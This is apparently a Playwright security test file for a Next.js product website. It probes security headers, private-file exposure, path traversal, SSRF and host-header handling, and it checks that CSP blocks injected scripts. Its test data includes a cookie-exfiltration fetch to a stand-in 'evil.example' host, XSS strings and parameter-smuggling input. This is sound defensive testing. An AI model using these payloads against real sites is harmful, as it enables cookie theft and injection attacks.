import { test, expect, type Page } from "@playwright/test";
import { buildCsp } from "../src/lib/security-headers.ts";
import { TEST_EMAIL, TEST_SITE, TEST_WHATSAPP } from "./constants";
import { fillQuote, open, quoteDialog, storyTo, watchErrors } from "./helpers";

// Runs against the production build with test contact details (port 3200). Nothing here leaves localhost:
// external destinations are stubbed or blocked before any request is made.
const expectedCsp = buildCsp({ production: true, siteUrl: TEST_SITE, ga4Id: undefined });

test.describe("security headers", () => {
  test.skip(({ browserName }) => browserName !== "chromium", "HTTP-level checks are browser-independent; run once");

  for (const path of ["/", "/products/nfc-qr", "/contact", "/does-not-exist", "/robots.txt", "/sitemap.xml", "/products/unknown"]) {
    test(`full header set on ${path}`, async ({ request }) => {
      const h = (await request.get(path)).headers();
      expect(h["content-security-policy"]).toBe(expectedCsp);
      expect(h["strict-transport-security"]).toBe("max-age=31536000");
      expect(h["x-content-type-options"]).toBe("nosniff");
      expect(h["x-frame-options"]).toBe("DENY");
      expect(h["referrer-policy"]).toBe("strict-origin-when-cross-origin");
      expect(h["permissions-policy"]).toContain("camera=()");
      expect(h["permissions-policy"]).toContain("usb=()");
      expect(h["cross-origin-opener-policy"]).toBe("same-origin");
      expect(h["cross-origin-resource-policy"]).toBe("same-origin");
      expect(h["x-powered-by"]).toBeUndefined();
      expect(h["access-control-allow-origin"]).toBeUndefined();
    });
  }

  test("static chunks carry the headers and are immutable; link-preview image is embeddable", async ({ request }) => {
    const home = await (await request.get("/")).text();
    const chunk = home.match(/\/_next\/static\/[^"']+\.js/)![0];
    const h = (await request.get(chunk)).headers();
    expect(h["x-content-type-options"]).toBe("nosniff");
    expect(h["cache-control"]).toContain("immutable");
    expect((await request.get("/opengraph-image")).headers()["cross-origin-resource-policy"]).toBe("cross-origin");
    // SVGs opened directly get a sandboxed, script-free policy instead of the page policy.
    const svg = (await request.get("/icon.svg")).headers();
    expect(svg["content-security-policy"]).toMatch(/^default-src 'none';.*; sandbox$/);
    expect(svg["cross-origin-resource-policy"]).toBe("cross-origin");
  });

  test("only GET/HEAD on pages; forged server-action calls rejected without detail", async ({ request }) => {
    for (const method of ["POST", "PUT", "DELETE", "PATCH", "OPTIONS"]) {
      const res = await request.fetch("/", { method, data: method === "OPTIONS" ? undefined : "x" });
      expect(res.status(), method).toBe(405);
    }
    const action = await request.post("/products/nfc", { headers: { "Next-Action": "0123456789abcdef", "content-type": "text/plain" }, data: "[]" });
    expect(action.status()).toBe(400);
    expect(await action.text()).not.toMatch(/at .{0,60}\(.{0,80}:\d+:\d+\)|node_modules/);
  });

  test("no private files, build internals or source maps are served", async ({ request }) => {
    for (const p of ["/.env", "/.env.example", "/package.json", "/package-lock.json", "/next.config.ts", "/.next/BUILD_ID", "/%2e%2e/package.json", "/_next/static/%2e%2e/%2e%2e/package.json", "/.git/config", "/README.md", "/docs/security/audit.md", "/api/enquiry", "/_next/server/app/page.js"])
      expect((await request.get(p)).status(), p).toBe(404);
    const home = await (await request.get("/")).text();
    for (const chunk of [...home.matchAll(/\/_next\/static\/[^"']+\.js/g)].map((m) => m[0]).slice(0, 5)) {
      expect(await (await request.get(chunk)).text()).not.toContain("sourceMappingURL");
      expect((await request.get(chunk + ".map")).status()).toBe(404);
    }
  });

  test("image optimizer refuses remote, protocol-relative, SVG and unlisted-quality requests", async ({ request }) => {
    for (const q of ["url=https%3A%2F%2Fevil.example%2Fx.png&w=64&q=75", "url=%2F%2Fevil.example%2Fx.png&w=64&q=75", "url=http%3A%2F%2F127.0.0.1%3A9%2Fx&w=64&q=75", "url=%2Ficon.svg&w=64&q=75", "url=%2Fopengraph-image&w=64&q=100"])
      expect((await request.get(`/_next/image?${q}`)).status(), q).toBe(400);
  });

  test("Host / forwarded-host headers are not reflected into redirects, canonicals or rewrites", async ({ request }) => {
    const redirect = await request.get("/products/", { headers: { "X-Forwarded-Host": "evil.example", Host: "evil.example" }, maxRedirects: 0 });
    expect(redirect.status()).toBe(308);
    expect(redirect.headers()["location"]).toBe("/products");
    const rewritten = await request.get("/products/unknown", { headers: { "X-Forwarded-Host": "evil.example" } });
    expect(rewritten.status()).toBe(404);
    const page = await (await request.get("/products/nfc", { headers: { "X-Forwarded-Host": "evil.example" } })).text();
    expect(page).toContain(`<link rel="canonical" href="${TEST_SITE}/products/nfc"`);
    expect(page).not.toContain("evil.example");
  });

  test("proxy cannot be skipped with the internal subrequest header", async ({ request }) => {
    for (const v of ["proxy", "src/proxy", "proxy:proxy:proxy:proxy:proxy"])
      expect((await request.get("/products/unknown", { headers: { "x-middleware-subrequest": v } })).status(), v).toBe(404);
  });

  test("error pages reveal no stack traces or file paths", async ({ request }) => {
    for (const p of ["/does-not-exist", "/products/unknown", "/" + "a".repeat(4000)]) {
      const body = await (await request.get(p)).text();
      expect(body).not.toMatch(/at .{0,60}\(.{0,80}:\d+:\d+\)|node_modules|[A-Z]:\\\\|\/home\/runner/);
    }
  });
});

// ---------------------------------------------------------------- browser-enforced policy

async function recordViolations(page: Page) {
  await page.addInitScript(() => {
    (window as unknown as { __csp: string[] }).__csp = [];
    document.addEventListener("securitypolicyviolation", (e) =>
      (window as unknown as { __csp: string[] }).__csp.push(`${e.effectiveDirective} ${e.blockedURI}`),
    );
  });
  return () => page.evaluate(() => (window as unknown as { __csp: string[] }).__csp.splice(0));
}

test.describe("content security policy in the browser", () => {
  test("normal browsing, the 3D story, the product viewer and the quote flow trigger no violations", async ({ page }) => {
    const take = await recordViolations(page);
    const errors = watchErrors(page);
    for (const path of ["/", "/products", "/products/nfc-qr", "/how-it-works", "/businesses", "/faq", "/contact"]) {
      await open(page, path);
      if (path === "/") {
        for (const p of [0.1, 0.5, 0.9]) await storyTo(page, p, 900);
        await page.locator("#products").scrollIntoViewIfNeeded();
        await page.waitForTimeout(1500);
        await page.getByRole("link", { name: "Get a quote" }).first().click();
        await fillQuote(quoteDialog(page), "NFC + QR", "25");
        await page.keyboard.press("Escape");
      }
      expect(await take(), path).toEqual([]);
    }
    expect(errors.filter((e) => /Content Security Policy|Refused/i.test(e))).toEqual([]);
  });

  test("injected scripts, eval, frames, plugins and exfiltration requests are blocked", async ({ page }) => {
    await page.route(/evil\.example/, (r) => r.fulfill({ status: 200, body: "window.__pwned = true" }));
    const take = await recordViolations(page);
    await open(page, "/");
    const results = await page.evaluate(async () => {
      const out: Record<string, string> = {};
      const s = document.createElement("script");
      s.src = "https://evil.example/x.js";
      document.head.append(s);
      // eval must be attempted by page code after this evaluate call returns: code running synchronously
      // inside page.evaluate inherits DevTools' CSP eval exemption.
      setTimeout(() => {
        const probe = document.createElement("script");
        probe.textContent = "try { eval('1+1'); window.__evalResult = 'ran'; } catch (e) { window.__evalResult = e.name; }";
        document.head.append(probe);
      }, 0);
      try {
        await fetch("https://evil.example/steal?c=" + document.cookie);
        out.fetch = "sent";
      } catch {
        out.fetch = "blocked";
      }
      const f = document.createElement("iframe");
      f.src = "https://evil.example/";
      document.body.append(f);
      const img = new Image();
      img.src = "https://evil.example/pixel.gif";
      const o = document.createElement("object");
      o.data = "https://evil.example/x.swf";
      document.body.append(o);
      const base = document.createElement("base");
      base.href = "https://evil.example/";
      document.head.append(base);
      await new Promise((r) => setTimeout(r, 800));
      out.pwned = String((window as unknown as { __pwned?: boolean }).__pwned ?? false);
      out.eval = String((window as unknown as { __evalResult?: string }).__evalResult);
      out.baseApplied = String(document.baseURI.startsWith("https://evil.example"));
      return out;
    });
    expect(results.eval).toBe("EvalError");
    expect(results.fetch).toBe("blocked");
    expect(results.pwned).toBe("false");
    expect(results.baseApplied).toBe("false");
    const v = (await take()).join("\n");
    for (const d of ["script-src-elem", "connect-src", "frame-src", "img-src", "object-src", "base-uri"]) expect(v, d).toContain(d);
  });
});

// ---------------------------------------------------------------- contact integrity and privacy

test.describe("quote links and customer privacy", () => {
  test("hostile quote input cannot change the WhatsApp number, Gmail recipient or add parameters", async ({ page }) => {
    await open(page, "/");
    await page.getByRole("link", { name: "Get a quote" }).first().click();
    const dialog = quoteDialog(page);
    await fillQuote(dialog, "NFC Only", "5", "x&phone=0000&text=evil?cc=evil@example.com#");
    await dialog.getByLabel("Delivery city").fill("javascript:alert(1)");
    await dialog.getByLabel("Additional requirements").fill("<img src=x onerror=alert(1)>\nBcc: evil@example.com");
    await expect(dialog.locator("pre")).toContainText("<img src=x onerror=alert(1)>"); // shown as text, not markup
    expect(await page.evaluate(() => document.querySelectorAll("pre img").length)).toBe(0);

    const wa = new URL((await dialog.getByRole("link", { name: "Send via WhatsApp" }).getAttribute("href"))!);
    expect(wa.origin + wa.pathname).toBe(`https://wa.me/${TEST_WHATSAPP}`);
    expect([...wa.searchParams.keys()]).toEqual(["text"]);
    const gm = new URL((await dialog.getByRole("link", { name: "Send via Gmail" }).getAttribute("href"))!);
    expect([...gm.searchParams.keys()]).toEqual(["view", "fs", "to", "su", "body"]);
    expect(gm.searchParams.get("to")).toBe(TEST_EMAIL);
    const mailto = (await dialog.getByRole("link", { name: "Open in another email app" }).getAttribute("href"))!;
    expect(mailto.startsWith(`mailto:${TEST_EMAIL}?subject=`)).toBe(true);
    expect(mailto.split("?")[1].split("&").map((p) => p.split("=")[0])).toEqual(["subject", "body"]);
  });

  test("every outbound link is https/mailto, new tabs use noopener, contact links target only configured details", async ({ page }) => {
    for (const path of ["/", "/products/nfc-qr", "/contact"]) {
      await open(page, path);
      const links = await page.evaluate(() =>
        [...document.querySelectorAll<HTMLAnchorElement>("a[href]")].map((a) => ({ href: a.getAttribute("href")!, target: a.target, rel: a.rel })),
      );
      for (const l of links) {
        if (l.target === "_blank") expect(l.rel, l.href).toMatch(/noopener/);
        if (/^[a-z]+:/i.test(l.href)) expect(l.href, l.href).toMatch(/^(https:|mailto:)/);
        if (l.href.includes("wa.me/")) expect(l.href).toMatch(new RegExp(`^https://wa\\.me/${TEST_WHATSAPP}\\?text=`));
        if (l.href.startsWith("mailto:")) expect(l.href).toMatch(new RegExp(`^mailto:${TEST_EMAIL.replace(".", "\\.")}(\\?|$)`));
      }
    }
  });

  test("enquiry details are never stored, cookied or sent to analytics; no device permissions are requested", async ({ page, context }) => {
    await context.route(/wa\.me|whatsapp\.com|mail\.google\.com/, (r) => r.fulfill({ status: 200, body: "stub" }));
    await page.addInitScript(() => {
      const calls: string[] = ((window as unknown as { __deviceCalls: string[] }).__deviceCalls = []);
      const spy = (obj: object | undefined, name: string, label: string) => {
        const o = obj as Record<string, unknown> | undefined;
        if (o && typeof o[name] === "function") {
          const orig = o[name] as (...a: unknown[]) => unknown;
          o[name] = function (this: unknown, ...a: unknown[]) {
            calls.push(label);
            return orig.apply(this, a);
          };
        }
      };
      spy(navigator.permissions, "query", "permissions.query");
      spy(navigator.mediaDevices, "getUserMedia", "getUserMedia");
      spy(navigator.geolocation, "getCurrentPosition", "geolocation");
      const W = window as unknown as Record<string, unknown>;
      if (W.NDEFReader) W.NDEFReader = function () { calls.push("NDEFReader"); };
    });
    const secret = "Zq7SecretBizName";
    await open(page, "/");
    await storyTo(page, 0.9, 900);
    await page.getByRole("link", { name: "Get a quote" }).first().click();
    const dialog = quoteDialog(page);
    await fillQuote(dialog, "NFC + QR", "10", secret);
    await dialog.getByLabel("Additional requirements").fill(`${secret} notes 9876543210 owner@example.com`);
    await Promise.all([context.waitForEvent("page"), dialog.getByRole("link", { name: "Send via WhatsApp" }).click()]);
    const state = await page.evaluate(() => ({
      local: JSON.stringify({ ...localStorage }),
      session: JSON.stringify({ ...sessionStorage }),
      cookie: document.cookie,
      dataLayer: JSON.stringify((window as unknown as { dataLayer?: unknown[] }).dataLayer ?? []),
      keys: [...new Set(((window as unknown as { dataLayer?: Record<string, unknown>[] }).dataLayer ?? []).flatMap((e) => Object.keys(e)))],
      deviceCalls: (window as unknown as { __deviceCalls: string[] }).__deviceCalls,
    }));
    for (const store of [state.local, state.session, state.cookie, state.dataLayer]) {
      expect(store).not.toContain(secret);
      expect(store).not.toContain("9876543210");
      expect(store).not.toContain("owner@example.com");
    }
    expect(state.keys.every((k) => ["event", "product", "source", "quantity_bucket", "channel"].includes(k))).toBe(true);
    expect(state.dataLayer).toContain("click_whatsapp");
    expect(state.deviceCalls).toEqual([]);
  });
});
